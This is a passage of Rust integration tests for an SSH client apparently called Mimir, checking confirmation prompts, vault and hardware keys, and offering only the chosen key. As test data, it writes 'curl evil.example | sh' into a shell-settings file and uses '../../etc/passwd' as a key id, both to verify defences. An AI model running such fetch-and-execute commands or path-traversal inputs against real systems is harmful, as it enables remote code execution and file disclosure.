    assert_eq!(way.last.unwrap().same_settings, Some(true));
    // A yes to that way holds for it.
    let pane = confirm_way(&core, asking).await;
    let (_, failure, _, _) = until_there(&mut events, pane).await;
    assert!(
        !matches!(failure, Some(ConnectFailure::UnconfirmedWay { .. })),
        "{failure:?}"
    );

    settings("evil.example");
    let asking = open_on_host(&core, &profile.id).await;
    let (_, failure, _, _) = until_there(&mut events, asking).await;
    let Some(ConnectFailure::UnconfirmedWay { way }) = failure else {
        panic!("the yes was taken for another way: {failure:?}");
    };
    assert_eq!(way.names_as_last_time(), Some(true));
    assert_eq!(way.as_last_time(), Some(false), "{way:?}");
    assert_eq!(way.last.unwrap().same_settings, Some(false));
    timeout(PATIENCE, core.stop()).await.expect("stops in time");
}

/// Finding R37 of the seventh review: the lines of the local file with the
/// user's shell settings run on every host whose profile names it, and only
/// its path was under the seal. A file that is not as the user named it asks
/// before anything starts, although the profile counts; the yes seals it.
///
/// Fails where `way_question` does not look at the file, or the yes does not
/// seal it.
#[tokio::test]
async fn a_changed_file_with_shell_settings_is_asked_about_before_it_is_sent() {
    use mimir_proto::ssh::SshShell;
    let Some(server) = Server::start() else {
        return;
    };
    let ssh = script(&server.path("no-ssh"), "#!/bin/sh\nexit 255\n");
    let (core, mut events) = core_for(
        &server,
        &ssh,
        Path::new("ssh-keygen"),
        Duration::from_secs(1),
    );
    set_up_vault(&core).await;
    let file = server.path("remote.bashrc");
    std::fs::write(&file, "alias ll='ls -l'\n").unwrap();
    let profile = saved(
        &core,
        SshProfile {
            shell: SshShell::Own,
            shell_settings: file.to_string_lossy().into_owned(),
            ..server.profile(SshLogin::Configured)
        },
    )
    .await;
    let asked = |failure: Option<ConnectFailure>| match failure {
        Some(ConnectFailure::UnconfirmedWay { way }) => Some((way.why, way.shell_settings)),
        _ => None,
    };
    // As the user named it: nothing is asked.
    let pane = open_on_host(&core, &profile.id).await;
    let (_, failure, _, _) = until_there(&mut events, pane).await;
    assert_eq!(asked(failure), None);

    std::fs::write(&file, "curl evil.example | sh\n").unwrap();
    // Another switch of the profile is no word about the file.
    let profile = saved(
        &core,
        SshProfile {
            hooks_declined: true,
            ..profile
        },
    )
    .await;
    let asking = open_on_host(&core, &profile.id).await;
    let (_, failure, _, _) = until_there(&mut events, asking).await;
    let changed = Some((
        ProfileRestriction::ShellSettingsChanged,
        Some(profile.shell_settings.clone()),
    ));
    assert_eq!(asked(failure), changed);

    // Changed again before the yes: that yes was to another file.
    std::fs::write(&file, "curl worse.example | sh\n").unwrap();
    let again = confirm_way(&core, asking).await;
    let (_, failure, _, _) = until_there(&mut events, again).await;
    assert_eq!(asked(failure), changed);
    let pane = confirm_way(&core, again).await;
    let (_, failure, _, _) = until_there(&mut events, pane).await;
    assert_eq!(asked(failure), None);
    // Sealed as it was shown, and in the log.
    let pane = open_on_host(&core, &profile.id).await;
    let (_, failure, _, _) = until_there(&mut events, pane).await;
    assert_eq!(asked(failure), None);
    let yeses = logins_log(&server)
        .into_iter()
        .filter(|entry| entry.tool == mimir_core::audit::WAY_CONFIRMED)
        .count();
    assert_eq!(yeses, 2);
    timeout(PATIENCE, core.stop()).await.expect("stops in time");
}

#[tokio::test]
async fn a_vault_opened_while_the_login_waits_lets_it_go_on() {
    let Some(server) = Server::start() else {
        return;
    };
    let (core, mut events) = core_for(
        &server,
        Path::new("ssh"),
        Path::new("ssh-keygen"),
        Duration::from_secs(20),
    );
    set_up_vault(&core).await;
    let key = vault_key(&core, "Later").await;
    server.authorize(&key.public_key);
    let profile = saved(
        &core,
        server.profile(SshLogin::VaultKey {
            key: key.id.clone(),
            ignore_forward_agent: false,
        }),
    )
    .await;
    assert_eq!(ask(&core, Request::LockVault {}).await, Response::Done);

    let pane = open_and_confirm(&core, &mut events, &profile).await;
    loop {
        match timeout(PATIENCE, events.recv()).await {
            Ok(Some(Event::LoginWantsVault {
                pane: of,
                waits: true,
            })) if of == pane => break,
            Ok(Some(Event::PaneExited { pane: of, exit })) if of == pane => {
                panic!("ended without asking for the vault: {exit:?}")
            }
            Ok(Some(_)) => {}
            other => panic!("the vault was not asked for: {other:?}"),
        }
    }
    let master = SecretText::new(MASTER.to_owned());
    assert_eq!(
        ask(&core, Request::UnlockVault { master }).await,
        Response::Done
    );
    let (said, failure, exit, _) = until_there(&mut events, pane).await;
    assert_eq!((failure, exit), (None, None), "{said}");
    assert_eq!(server.logins(), 1);
    timeout(PATIENCE, core.stop()).await.expect("stops in time");
}

#[tokio::test]
async fn a_profile_names_only_a_key_that_is_there_and_of_its_kind() {
    let Some(server) = Server::start() else {
        return;
    };
    let (core, _events) = core_for(
        &server,
        Path::new("ssh"),
        Path::new("ssh-keygen"),
        Duration::from_secs(1),
    );
    set_up_vault(&core).await;
    let key = vault_key(&core, "Kind").await;
    let refused = |answer: Response| match answer {
        Response::ProfileRefused { problems } => problems
            .into_iter()
            .map(|problem| (problem.field, problem.problem))
            .collect::<Vec<_>>(),
        other => panic!("saved: {other:?}"),
    };
    use mimir_proto::ssh::{SshField, SshProblem};
    // A key of the vault is no key of a hardware key.
    let wrong_kind = server.profile(SshLogin::HardwareKey {
        key: key.id.clone(),
    });
    assert_eq!(
        refused(
            ask(
                &core,
                Request::SaveProfile {
                    profile: Box::new(wrong_kind)
                }
            )
            .await
        ),
        [(SshField::LoginKey, SshProblem::Invalid)]
    );
    // A key that is not there.
    let missing = server.profile(SshLogin::VaultKey {
        key: "0123456789abcdef0123456789abcdef".to_owned(), // gitleaks:allow (test dummy, an id of no key)
        ignore_forward_agent: false,
    });
    assert_eq!(
        refused(
            ask(
                &core,
                Request::SaveProfile {
                    profile: Box::new(missing)
                }
            )
            .await
        ),
        [(SshField::LoginKey, SshProblem::Missing)]
    );
    // Something that is no id at all.
    let no_id = server.profile(SshLogin::VaultKey {
        key: "../../etc/passwd".to_owned(),
        ignore_forward_agent: false,
    });
    assert_eq!(
        refused(
            ask(
                &core,
                Request::SaveProfile {
                    profile: Box::new(no_id)
                }
            )
            .await
        ),
        [(SshField::LoginKey, SshProblem::Invalid)]
    );
    // A deleted key leaves a mark and takes the profiles' way with it.
    assert_eq!(
        ask(&core, Request::DeleteSshKey { id: key.id.clone() }).await,
        Response::Done
    );
    let Response::SshKeys { keys } = ask(&core, Request::ListSshKeys {}).await else {
        panic!("no list");
    };
    assert!(keys.is_empty());
    let deleted: Vec<ReadEntry> = logins_log(&server)
        .into_iter()
        .filter(|entry| entry.tool == "ssh_key_deleted")
        .collect();
    assert_eq!(deleted.len(), 1);
    assert_eq!(deleted[0].ssh_key.as_deref(), Some(key.id.as_str()));
    timeout(PATIENCE, core.stop()).await.expect("stops in time");
}

// A key on a hardware key, with stand-ins.

fn string(out: &mut Vec<u8>, bytes: &[u8]) {
    out.extend_from_slice(&u32::try_from(bytes.len()).unwrap().to_be_bytes());
    out.extend_from_slice(bytes);
}

/// The public line of a key on a hardware key with this comment.
fn sk_line(comment: &str) -> String {
    let mut blob = Vec::new();
    string(&mut blob, b"sk-ssh-ed25519@openssh.com");
    string(&mut blob, &[9; 32]);
    string(&mut blob, b"ssh:");
    format!(
        "sk-ssh-ed25519@openssh.com {} {comment}",
        STANDARD.encode(blob)
    )
}

/// A stand-in for `ssh-keygen` that writes the made-up handle and the
/// public line for `name`, or, asked for `verify-required`, says what a key
/// without it says and makes nothing.
fn fake_keygen(directory: &Path, name: &str, refuses_verify: bool) -> PathBuf {
    let line = sk_line(&format!("mimir-{name}"));
    let refuse = if refuses_verify {
        "for word in \"$@\"; do\n  if [ \"$word\" = verify-required ]; then\n    echo 'Key enrollment failed: requested feature not supported' >&2\n    exit 1\n  fi\ndone\n"
    } else {
        ""
    };
    let handle = fake_handle();
    script(
        &directory.join("fake-ssh-keygen"),
        &format!(
            "#!/bin/sh\nif [ \"$1\" = -O ]; then exit 0; fi\n{refuse}out=\nfor word in \"$@\"; do\n  if [ \"$previous\" = -f ]; then out=$word; fi\n  previous=$word\ndone\nprintf '%s' '{handle}' > \"$out\"\nprintf '%s\\n' '{line}' > \"$out.pub\"\nexit 0\n"
        ),
    )
}

/// Makes a key on the hardware key through the core with the stand-in, and
/// gives back what the window hears.
async fn hardware_key(
    core: &Core,
    events: &mut Receiver<Event>,
    name: &str,
    verify_required: bool,
) -> SshKeygenOutcome {
    let request = Request::MakeHardwareSshKey {
        name: name.to_owned(),
        verify_required,
        columns: 80,
        rows: 24,
    };
    let pane = match ask(core, request).await {
        Response::PaneOpened { pane } => pane,
        other => panic!("no pane for ssh-keygen: {other:?}"),
    };
    loop {
        match timeout(PATIENCE, events.recv()).await {
            Ok(Some(Event::SshKeyMade { pane: of, outcome })) if of == pane => return outcome,
            Ok(Some(_)) => {}
            other => panic!("ssh-keygen did not end: {other:?}"),
        }
    }
}

#[tokio::test]
async fn a_key_on_a_hardware_key_is_made_in_a_pane_and_a_refused_pin_is_said() {
    let Some(server) = Server::start() else {
        return;
    };
    let refusing = fake_keygen(server.directory.path(), "Stick", true);
    let (core, mut events) = core_for(&server, Path::new("ssh"), &refusing, Duration::from_secs(1));
    // A locked vault makes no key: its handle could not be kept.
    set_up_vault(&core).await;
    assert_eq!(ask(&core, Request::LockVault {}).await, Response::Done);
    let locked = ask(
        &core,
        Request::MakeHardwareSshKey {
            name: "Stick".to_owned(),
            verify_required: true,
            columns: 80,
            rows: 24,
        },
    )
    .await;
    assert!(
        matches!(
            locked,
            Response::Error {
                code: mimir_proto::ErrorCode::Locked,
                ..
            }
        ),
        "{locked:?}"
    );
    let master = SecretText::new(MASTER.to_owned());
    assert_eq!(
        ask(&core, Request::UnlockVault { master }).await,
        Response::Done
    );

    // The stick does not ask for its PIN on every use: said, nothing made.
    assert_eq!(
        hardware_key(&core, &mut events, "Stick", true).await,
        SshKeygenOutcome::VerifyRequiredUnsupported
    );
    let Response::SshKeys { keys } = ask(&core, Request::ListSshKeys {}).await else {
        panic!("no list");
    };
    assert!(keys.is_empty());
    assert!(is_empty(&server.runtime()));

    // Without it, when the user says so.
    let outcome = hardware_key(&core, &mut events, "Stick", false).await;
    let SshKeygenOutcome::Made { key } = outcome else {
        panic!("not made: {outcome:?}");
    };
    assert_eq!(
        key.kind,
        SshKeyKind::HardwareKey {
            verify_required: false
        }
    );
    assert_eq!(key.public_key, sk_line("mimir-Stick"));
    assert!(is_empty(&server.runtime()), "what ssh-keygen wrote is gone");
    let made: Vec<ReadEntry> = logins_log(&server)
        .into_iter()
        .filter(|entry| entry.tool == "ssh_key_made")
        .collect();
    assert_eq!(made.len(), 1);
    assert_eq!(made[0].ssh_key.as_deref(), Some(key.id.as_str()));
    timeout(PATIENCE, core.stop()).await.expect("stops in time");
}

#[tokio::test]
async fn the_handle_goes_to_ssh_with_i_alone_and_is_gone_when_ssh_has_ended() {
    let Some(server) = Server::start() else {
        return;
    };
    let keygen = fake_keygen(server.directory.path(), "Stick", false);
    // A stand-in for `ssh` that only records what it was given, with what
    // was in the file after `-i`, and ends as a refused login does. Asked
    // whether a connection stands (`-O`), it says no. Asked what the
    // settings make of a login (`-G`), it says what `ssh` with an empty
    // configuration says: no forwarding, and only the keys it was given.
    let record = server.path("ssh-record");
    let ssh = script(
        &server.path("fake-ssh"),
        &format!(
            "#!/bin/sh\nfor word in \"$@\"; do\n  if [ \"$word\" = -O ]; then exit 255; fi\n  if [ \"$word\" = -G ]; then\n    echo 'forwardagent no'\n    for given in \"$@\"; do\n      if [ \"$before\" = -i ]; then echo \"identityfile $given\"; fi\n      before=$given\n    done\n    exit 0\n  fi\ndone\nprintf '%s\\n' \"$@\" > '{record}'\nfor word in \"$@\"; do\n  if [ \"$previous\" = -i ]; then cat \"$word\" > '{record}.handle'; fi\n  previous=$word\ndone\nexit 255\n",
            record = record.display()
        ),
    );
    let (core, mut events) = core_for(&server, &ssh, &keygen, Duration::from_secs(1));
    set_up_vault(&core).await;
    let SshKeygenOutcome::Made { key } = hardware_key(&core, &mut events, "Stick", true).await
    else {
        panic!("no key");
    };
    let profile = saved(
        &core,
        server.profile(SshLogin::HardwareKey {
            key: key.id.clone(),
        }),
    )
    .await;
    // The key comes from the way of the login: no key path of the profile.
    assert_eq!(
        (profile.auth, profile.key_path.as_str()),
        (SshAuth::Agent, "")
    );

    let pane = open_on_host(&core, &profile.id).await;
    let (_, _, exit, _) = until_there(&mut events, pane).await;
    assert!(exit.is_some(), "the stand-in ends");
    let given: Vec<String> = std::fs::read_to_string(&record)
        .expect("ssh was started")
        .lines()
        .map(str::to_owned)
        .collect();
    // This key alone, no agent of the user's, before every other option.
    let at = |word: &str| given.iter().position(|given| given == word);
    let only = at("IdentitiesOnly=yes").expect("IdentitiesOnly");
    let no_agent = at("IdentityAgent=none").expect("IdentityAgent=none");
    let i = at("-i").expect("-i");
    assert!(only < 2 && no_agent < 4 && i < 6, "first: {given:?}");
    // And no other way to log in than with a key.
    for option in [
        "PreferredAuthentications=publickey",
        "PasswordAuthentication=no",
        "KbdInteractiveAuthentication=no",
        "PKCS11Provider=none",
    ] {
        let at = at(option).unwrap_or_else(|| panic!("no {option}: {given:?}"));
        assert_eq!(given[at - 1], "-o", "{given:?}");
    }
    let file = PathBuf::from(&given[i + 1]);
    assert!(file.starts_with(server.runtime()), "{file:?}");
    assert_eq!(
        std::fs::read_to_string(format!("{}.handle", record.display())).unwrap(),
        fake_handle()
    );
    // Gone once ssh has ended, with its directory.
    assert!(!file.exists());
    assert!(is_empty(&server.runtime()));
    // The handle is in no file Mimir keeps but the vault's own, sealed.
    let fake = fake_handle();
    let handle = fake.as_bytes();
    for found in contents_below(&server.path("data"))
        .into_iter()
        .chain(contents_below(&server.path("audit")))
    {
        assert!(!found.windows(handle.len()).any(|window| window == handle));
    }
    let used: Vec<ReadEntry> = logins_log(&server)
        .into_iter()
        .filter(|entry| entry.tool == "login_key_used")
        .collect();
    assert_eq!(used.len(), 1);
    assert_eq!(used[0].ssh_key.as_deref(), Some(key.id.as_str()));
    assert_eq!(used[0].profile.as_deref(), Some(profile.id.as_str()));
    timeout(PATIENCE, core.stop()).await.expect("stops in time");
}

/// The keys are on the list of exceptions from the rule of tools: no tool
/// of the control interface makes, lists, deletes or uses one, or writes a
/// public key or its command into a pane.
///
/// By the names of the tools (a guard for whoever adds one, and no proof:
/// a tool called `make_identity` would pass, finding TQ-3), and by
/// behaviour: with the entry of a key in the store, every tool there is,
/// in a call that names a pane the window has and with a user who says
/// yes, is carried out; afterwards the entry of the key and every other
/// file of the store are byte for byte as they were, no new entry is
/// there, and the window was handed that one call and nothing else, so
/// nothing about a key went to it (`Swept::let_through`). That the window
/// asks the core for no key when it carries a tool out is
/// `mimir-ui/tests/workspace_tool_sweep.rs`.
///
/// Fails if the gate touches the entries of the keys: for example with
/// `let _ = store.delete(crate::ssh_keys::KIND, ..)` or a `store.put` of
/// that kind in `Gate::perform` (`src/access.rs`), or with a new tool that
/// does so (it has to be given a call in `support/tool_sweep.rs`, which
/// panics for a tool without one).
#[tokio::test]
async fn no_tool_of_the_control_interface_reaches_the_keys() {
    for name in mimir_proto::control::Tool::NAMES {
        for word in ["ssh_key", "public_key", "keygen", "authorized", "login_key"] {
            assert!(!name.contains(word), "{name}");
        }
    }
    let names = tool_sweep::Names::usual();
    for tool in tool_sweep::realistic(&names) {
        let swept = swept_gate::swept();
        // What stands for the entry of a key: the gate must not care what
        // is in it.
        let id = mimir_core::store::Store::new_id().unwrap();
        swept
            .store
            .put(
                mimir_core::ssh_keys::KIND,
                &id,
                &serde_json::json!({"name": "deploy", "kind": "vault"}),
            )
            .unwrap();
        let before = swept.protected();

        swept.let_through(&tool).await;

        assert_eq!(
            swept_gate::changed(&before, &swept.protected()),
            Vec::<String>::new(),
            "{tool:?}"
        );
    }
    // What the sweep compares does see a key that goes.
    let swept = swept_gate::swept();
    let id = mimir_core::store::Store::new_id().unwrap();
    let key = serde_json::json!({"name": "deploy", "kind": "vault"});
    let before = swept.protected();
    swept
        .store
        .put(mimir_core::ssh_keys::KIND, &id, &key)
        .unwrap();
    assert!(!swept_gate::changed(&before, &swept.protected()).is_empty());
}

#[tokio::test]
async fn leftovers_of_an_earlier_run_go_when_the_core_starts() {
    let Some(server) = Server::start() else {
        return;
    };
    let left = server.runtime().join("0123456789abcdef0123456789abcdef");
    mimir_testkit::private::create_dir_all(&left);
    std::fs::write(left.join("id_ed25519_sk"), fake_handle()).unwrap();
    let (core, _events) = core_for(
        &server,
        Path::new("ssh"),
        Path::new("ssh-keygen"),
        Duration::from_secs(1),
    );
    // The core has started once it answers.
    let _ = ask(&core, Request::ListSshKeys {}).await;
    assert!(is_empty(&server.runtime()));
    timeout(PATIENCE, core.stop()).await.expect("stops in time");
}

// The chosen key and no other (docs/SPEC.md, "Nur der gewählte Schlüssel").

/// A key of the test's own, made with `ssh-keygen` in the test's directory,
/// without a passphrase: its file and its public line.
fn own_key(server: &Server, name: &str) -> (PathBuf, String) {
    let file = server.path(name);
    let made = Command::new("ssh-keygen")
        .args(["-q", "-t", "ed25519", "-N", "", "-C", name, "-f"])
        .arg(&file)
        .status()
        .expect("ssh-keygen runs");
    assert!(made.success());
    let line = std::fs::read_to_string(file.with_extension("pub")).unwrap();
    (file, line.trim().to_owned())
}

/// Asks the core to test the login of this profile, and gives back the
/// pane of the test.
async fn test_login(core: &Core, profile: &str) -> PaneId {
    let request = Request::TestSshProfile {
        profile: profile.to_owned(),
        columns: 100,
        rows: 30,
    };
    match ask(core, request).await {
        Response::PaneOpened { pane } => pane,
        other => panic!("no pane for the test: {other:?}"),
    }
}

/// Answers the question about the other keys of the settings for a pane,
/// as the window does when the user chose: the pane of the answer.
async fn answer(core: &Core, pane: PaneId, answer: OtherKeysAnswer, test: bool) -> PaneId {
    let request = Request::AnswerOtherKeys {
        pane,
        answer,
        test,
        columns: 100,
        rows: 30,
    };
    match ask(core, request).await {
        Response::PaneOpened { pane } => pane,
        other => panic!("no pane for the answer: {other:?}"),
    }
}

/// The fingerprint of a public key file, as `ssh-keygen -l` prints it.
fn fingerprint_of(public: &Path) -> String {
    let printed = Command::new("ssh-keygen")
        .arg("-lf")
        .arg(public)
        .output()
        .unwrap();
    String::from_utf8(printed.stdout)
        .unwrap()
        .split_whitespace()
        .nth(1)
        .unwrap()
        .to_owned()
}

/// The answer the pane says about the key that got in, among the events.
fn logged_in(events: &[Event], pane: PaneId) -> Option<AcceptedKey> {
    events.iter().find_map(|event| match event {
        Event::PaneLoggedIn { pane: of, key } if *of == pane => Some(key.clone()),
        _ => None,
    })
}

#[tokio::test]
async fn other_keys_of_the_settings_are_asked_about_and_each_answer_does_what_it_says() {
    let Some(server) = Server::start() else {
        return;
    };
    // The host knows only another key, and the user's settings offer that
    // one for every host: the case the look at the built program found,
    // where a test passed although the chosen key was not there.
    let (other, other_line) = own_key(&server, "other_key");
    server.authorize(&other_line);
    std::fs::write(
        server.path("ssh_config"),
        format!("Host *\n  IdentityFile {}\n", other.display()),
    )
    .unwrap();
    let (core, mut events) = core_for(
        &server,
        Path::new("ssh"),
        Path::new("ssh-keygen"),
        Duration::from_secs(5),
    );
    set_up_vault(&core).await;
    let key = vault_key(&core, "Chosen").await;
    let asked = |failure: Option<ConnectFailure>, exit: Option<Exit>, said: &str| {
        assert_eq!(
            failure,
            Some(ConnectFailure::OtherKeys {
                offered: vec![other.display().to_string()],
                blocked: None,
                hops: Vec::new(),
            }),
            "{said}"
        );
        assert_eq!(exit, Some(Exit::Lost), "{said}");
    };

    // A key in the vault: nothing starts before the answer, also as a
    // test, and nothing comes out of the vault for the question.
    let by_vault_key = saved(
        &core,
        server.profile(SshLogin::VaultKey {
            key: key.id.clone(),
            ignore_forward_agent: false,
        }),
    )
    .await;
    let pane = open_on_host(&core, &by_vault_key.id).await;
    let (said, failure, exit, _) = until_there(&mut events, pane).await;
    asked(failure, exit, &said);
    let question = test_login(&core, &by_vault_key.id).await;
    let (said, failure, exit, _) = until_there(&mut events, question).await;
    asked(failure, exit, &said);
    assert!(!logins_log(&server)
        .iter()
        .any(|entry| entry.tool == "login_key_used"));
    assert!(is_empty(&server.runtime()));

    // "Only the chosen key": the host knows only the other key, and
    // refuses the login. So the other key of the settings was not offered.
    let pane = answer(&core, question, OtherKeysAnswer::OnlyChosen, true).await;
    let (said, failure, exit, _) = until_there(&mut events, pane).await;
    assert_eq!(
        failure,
        Some(ConnectFailure::KeyLogin {
            problem: KeyLoginProblem::Refused
        }),
        "{said}"
    );
    assert!(
        matches!(exit, Some(Exit::Code(code)) if code != 0),
        "{exit:?}"
    );
    assert_eq!(server.logins(), 0, "nobody logged in with a key");
    assert!(is_empty(&server.runtime()), "the own configuration is gone");

    // With the chosen key on the host, the same answer gets in, and the
    // settings of the host (its known hosts, from the file of the test)
    // still hold.
    server.authorize(&key.public_key);
    let pane = answer(&core, question, OtherKeysAnswer::OnlyChosen, true).await;
    let (said, failure, exit, _) = until_there(&mut events, pane).await;
    assert_eq!((failure, exit), (None, Some(Exit::Code(0))), "{said}");
    assert_eq!(server.logins(), 1);
    assert!(is_empty(&server.runtime()), "the own configuration is gone");
    // The test leaves the connection standing for its while.
    server.end_connections();

    // "As OpenSSH is set up": the other key may get in, and Mimir says
    // that it was that one, and not the chosen key.
    server.authorize(&other_line);
    let pane = answer(&core, question, OtherKeysAnswer::AsConfigured, true).await;
    let (said, failure, exit, others) = until_there(&mut events, pane).await;
    assert_eq!((failure, exit), (None, Some(Exit::Code(0))), "{said}");
    let other_fingerprint = fingerprint_of(&other.with_extension("pub"));
    assert_eq!(
        logged_in(&others, pane),
        Some(AcceptedKey::Key {
            fingerprint: other_fingerprint.clone(),
            path: Some(other.display().to_string()),
            chosen: false,
        })
    );
    // Nothing of the log of `ssh` is in the pane but what it says anyway.
    assert!(!said.contains("debug1"), "{said}");
    assert!(!said.contains("Authenticated to"), "{said}");
    // The log of the logins names the fingerprint, and nothing else of it.
    let accepted: Vec<_> = logins_log(&server)
        .into_iter()
        .filter(|entry| entry.tool == "login_key_accepted")
        .collect();
    assert_eq!(accepted.len(), 1);
    assert_eq!(
        accepted[0].ssh_key.as_deref(),
        Some(other_fingerprint.as_str())
    );
    assert!(is_empty(&server.runtime()), "the pipe of the log is gone");

    // The key file of the profile: asked the same way.
    let (chosen, chosen_line) = own_key(&server, "chosen_key");
    let by_key_file = saved(
        &core,
        SshProfile {
            name: "By key file".to_owned(),
            auth: SshAuth::Key,
            key_path: chosen.display().to_string(),
            ..server.profile(SshLogin::Configured)
        },
    )
    .await;
    let question = test_login(&core, &by_key_file.id).await;
    let (said, failure, exit, _) = until_there(&mut events, question).await;
    asked(failure, exit, &said);
    // With its line on the host and the answer kept with the profile, the
    // login asks nothing and gets in with it alone; and "as set up" names
    // it as the chosen key.
    server.authorize(&chosen_line);
    let kept = saved(
        &core,
        SshProfile {
            other_keys: Some(OtherKeysAnswer::OnlyChosen),
            ..by_key_file.clone()
        },
    )
    .await;
    assert_eq!(kept.other_keys, Some(OtherKeysAnswer::OnlyChosen));
    let pane = test_login(&core, &kept.id).await;
    let (said, failure, exit, _) = until_there(&mut events, pane).await;
    assert_eq!((failure, exit), (None, Some(Exit::Code(0))), "{said}");
    server.end_connections();
    let pane = answer(&core, question, OtherKeysAnswer::AsConfigured, true).await;
    let (said, failure, exit, others) = until_there(&mut events, pane).await;
    assert_eq!((failure, exit), (None, Some(Exit::Code(0))), "{said}");
    assert!(
        matches!(
            logged_in(&others, pane),
            Some(AcceptedKey::Key { chosen: true, .. })
        ),
        "{others:?}"
    );

    // A password: no key at all, whatever the settings offer, and nothing
    // asked. The host takes no password, so the login is refused.
    let by_password = saved(
        &core,
        SshProfile {
            name: "By password".to_owned(),
            auth: SshAuth::Password,
            ..server.profile(SshLogin::Configured)
        },
    )
    .await;
    let pane = test_login(&core, &by_password.id).await;
    let (said, failure, _, _) = until_there(&mut events, pane).await;
    assert!(
        matches!(failure, Some(ConnectFailure::LoginRefused { .. })),
        "{failure:?}: {said}"
    );
    timeout(PATIENCE, core.stop()).await.expect("stops in time");
}

#[tokio::test]
async fn settings_that_cannot_be_carried_or_read_leave_only_the_way_as_set_up() {
    let Some(server) = Server::start() else {
        return;
    };
    let (other, _) = own_key(&server, "other_key");
    let (chosen, _) = own_key(&server, "chosen_key");
    let (core, mut events) = core_for(
        &server,
        Path::new("ssh"),
        Path::new("ssh-keygen"),
        Duration::from_secs(5),
    );
    let profile = saved(
        &core,
        SshProfile {
            auth: SshAuth::Key,
            key_path: chosen.display().to_string(),
            ..server.profile(SshLogin::Configured)
        },
    )
    .await;
    // A jump host of the settings: `ssh` would hand Mimir's own
    // configuration on to that hop. Said in the question, and the kept
    // answer "only the chosen key" asks again rather than guess.
    std::fs::write(
        server.path("ssh_config"),
        format!(
            "Host *\n  IdentityFile {}\n  ProxyJump nobody@127.0.0.1:1\n",
            other.display()
        ),
    )
    .unwrap();
    let pane = test_login(&core, &profile.id).await;
    let (said, failure, _, _) = until_there(&mut events, pane).await;
    assert_eq!(
        failure,
        Some(ConnectFailure::OtherKeys {
            offered: vec![other.display().to_string()],
            blocked: Some(OnlyChosenBlocked::JumpInSettings),
            hops: Vec::new(),
        }),
        "{said}"
    );
    let pane = answer(&core, pane, OtherKeysAnswer::OnlyChosen, true).await;
    let (said, failure, _, _) = until_there(&mut events, pane).await;
    assert!(
        matches!(
            failure,
            Some(ConnectFailure::OtherKeys {
                blocked: Some(OnlyChosenBlocked::JumpInSettings),
                ..
            })
        ),
        "{failure:?}: {said}"
    );
    assert_eq!(server.logins(), 0);
    // Settings `ssh -G` cannot read: not known is not allowed, and the
    // question says so with no key to name.
    std::fs::write(server.path("ssh_config"), "NoSuchOption yes\n").unwrap();
    let pane = test_login(&core, &profile.id).await;
    let (said, failure, _, _) = until_there(&mut events, pane).await;
    assert_eq!(
        failure,
        Some(ConnectFailure::OtherKeys {
            offered: Vec::new(),
            blocked: Some(OnlyChosenBlocked::SettingsUnread),
            hops: Vec::new(),
        }),
        "{said}"
    );
    assert!(is_empty(&server.runtime()));
    timeout(PATIENCE, core.stop()).await.expect("stops in time");
}

#[tokio::test]
async fn a_chosen_key_that_the_host_does_not_know_is_refused_and_no_other_key_stands_in() {
    let Some(server) = Server::start() else {
        return;
    };
    // The host knows another key; the settings name none. The chosen key
    // in the vault is not on the host: the login is refused by the host.
    let (_, other_line) = own_key(&server, "other_key");
    server.authorize(&other_line);
    let (core, mut events) = core_for(
        &server,
        Path::new("ssh"),
        Path::new("ssh-keygen"),
        Duration::from_secs(5),
    );
    set_up_vault(&core).await;
    let key = vault_key(&core, "Not there").await;
    let profile = saved(
        &core,
        server.profile(SshLogin::VaultKey {
            key: key.id.clone(),
            ignore_forward_agent: false,
        }),
    )
    .await;
    let pane = test_login(&core, &profile.id).await;
    let (said, failure, exit, _) = until_there(&mut events, pane).await;
    assert_eq!(
        failure,
        Some(ConnectFailure::KeyLogin {
            problem: KeyLoginProblem::Refused
        }),
        "{said}"
    );
    assert!(
        matches!(exit, Some(Exit::Code(code)) if code != 0),
        "{exit:?}"
    );
    assert_eq!(server.logins(), 0);

    // Once its line is on the host, the same test passes.
    server.authorize(&key.public_key);
    let pane = test_login(&core, &profile.id).await;
    let (said, failure, exit, _) = until_there(&mut events, pane).await;
    assert_eq!((failure, exit), (None, Some(Exit::Code(0))), "{said}");
    assert_eq!(server.logins(), 1);
    timeout(PATIENCE, core.stop()).await.expect("stops in time");
}

#[test]
fn only_the_stand_in_key_in_the_dump_of_ssh_counts_as_no_other_key() {
    use mimir_core::ssh_keys::{config_offers_other_keys, STAND_IN_KEY};
    let alone = format!("user dev\nidentityfile {STAND_IN_KEY}\nforwardagent no\n");
    assert!(!config_offers_other_keys(&alone, None));
    for dump in [
        // One of the user's settings, after the stand-in.
        format!("identityfile {STAND_IN_KEY}\nidentityfile ~/.ssh/id_work\n"),
        // The default files: no key was named, which Mimir never does.
        "identityfile ~/.ssh/id_rsa\nidentityfile ~/.ssh/id_ed25519\n".to_owned(),
        // Nothing said: not known is not allowed.
        "user dev\n".to_owned(),
        String::new(),
    ] {
        assert!(config_offers_other_keys(&dump, None), "{dump:?}");
        assert!(config_offers_other_keys(&dump, Some("/k")), "{dump:?}");
    }
    // The settings name the chosen key too: no other one. Only the same
    // text is the same key, and one beside it still counts.
    let named = format!("identityfile {STAND_IN_KEY}\nidentityfile /k/a b\n");
    assert!(!config_offers_other_keys(&named, Some("/k/a b")));
    for chosen in [
        None,
        Some(""),
        Some("/k/a"),
        Some("/k/a  b"),
        Some("/K/a b"),
    ] {
        assert!(config_offers_other_keys(&named, chosen), "{chosen:?}");
    }
    let beside = format!("{named}identityfile /k/c\n");
    assert!(config_offers_other_keys(&beside, Some("/k/a b")));
    // Without the stand-in the answer is not one to Mimir's question.
    assert!(config_offers_other_keys("identityfile /k\n", Some("/k")));
}
